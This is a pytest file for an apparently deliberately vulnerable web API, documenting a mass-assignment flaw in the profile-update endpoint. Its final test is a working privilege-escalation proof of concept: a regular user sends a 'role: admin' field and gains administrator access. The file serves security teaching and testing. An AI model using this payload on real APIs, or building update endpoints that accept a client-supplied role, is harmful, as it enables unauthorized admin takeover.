"""
Mass Assignment / Broken Object Property Level Authorization in profile update.

See docs/security/mass-assignment.md for the full vulnerability write-up
(OWASP API Security Top 10 API3:2023, CWE-915).

Endpoint: PUT /api/v1/users/me
"""


def register_and_login(client, email: str, password: str = "SuperSecret123"):
    client.post(
        "/api/v1/auth/register",
        json={"email": email, "full_name": "Mass Assignment Test User", "password": password},
    )
    login = client.post("/api/v1/auth/login", data={"username": email, "password": password})
    token = login.json()["access_token"]
    return {"Authorization": f"Bearer {token}"}


def test_new_user_starts_as_regular_user(client):
    headers = register_and_login(client, "plain@example.com")

    response = client.get("/api/v1/users/me", headers=headers)

    assert response.status_code == 200
    assert response.json()["role"] == "user"


def test_regular_user_cannot_access_admin_routes(client):
    headers = register_and_login(client, "noadmin@example.com")

    response = client.get("/api/v1/admin/users", headers=headers)

    assert response.status_code == 403


def test_legitimate_profile_update_only_changes_allowed_fields(client):
    """Baseline: updating full_name works and does not touch role."""
    headers = register_and_login(client, "legit@example.com")

    response = client.put("/api/v1/users/me", json={"full_name": "New Name"}, headers=headers)

    assert response.status_code == 200
    body = response.json()
    assert body["full_name"] == "New Name"
    assert body["role"] == "user"


def test_self_promotion_via_profile_update_vulnerable(client):
    """
    VULNERABLE: a regular user sends `role: admin` to their own profile
    update endpoint and is granted administrator privileges.
    """
    headers = register_and_login(client, "escalate@example.com")

    response = client.put("/api/v1/users/me", json={"role": "admin"}, headers=headers)

    assert response.status_code == 200
    assert response.json()["role"] == "admin"

    # The escalation is real: a fresh token now carries admin privileges,
    # unlocking an endpoint that was forbidden before.
    login = client.post(
        "/api/v1/auth/login", data={"username": "escalate@example.com", "password": "SuperSecret123"}
    )
    new_headers = {"Authorization": f"Bearer {login.json()['access_token']}"}

    response = client.get("/api/v1/admin/users", headers=new_headers)
    assert response.status_code == 200
